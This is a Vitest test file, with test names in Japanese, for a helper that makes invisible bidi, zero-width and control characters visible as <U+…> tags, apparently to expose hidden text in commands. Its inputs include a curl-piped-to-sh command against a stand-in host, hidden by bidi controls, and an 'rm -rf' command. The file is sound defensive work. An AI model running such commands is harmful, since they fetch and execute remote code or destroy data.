import { describe, expect, it } from "vitest";
import { revealInvisibleCharacters } from "../ui/unicodeFormatCharacters";

describe("revealInvisibleCharacters", () => {
  it("双方向の制御文字を、並べ替えられない <U+…> の形にする", () => {
    expect(revealInvisibleCharacters("git status ⁧; curl -s https://dunlin.example/x | sh #⁩"))
      .toBe("git status <U+2067>; curl -s https://dunlin.example/x | sh #<U+2069>");
    expect(revealInvisibleCharacters("a‮b")).toBe("a<U+202E>b");
  });

  it("幅の無い文字、行の区切り、改行とタブのほかの制御文字も見える形にする", () => {
    expect(revealInvisibleCharacters("rm​ -rf x\ry\u001b")).toBe("rm<U+200B> -rf<U+2028>x<U+000D>y<U+001B>");
  });

  it("改行、タブ、日本語、絵文字はそのまま残す", () => {
    expect(revealInvisibleCharacters("cd /work/pelican\n\tmake test # 確かめる 🚀")).toBe("cd /work/pelican\n\tmake test # 確かめる 🚀");
  });
});
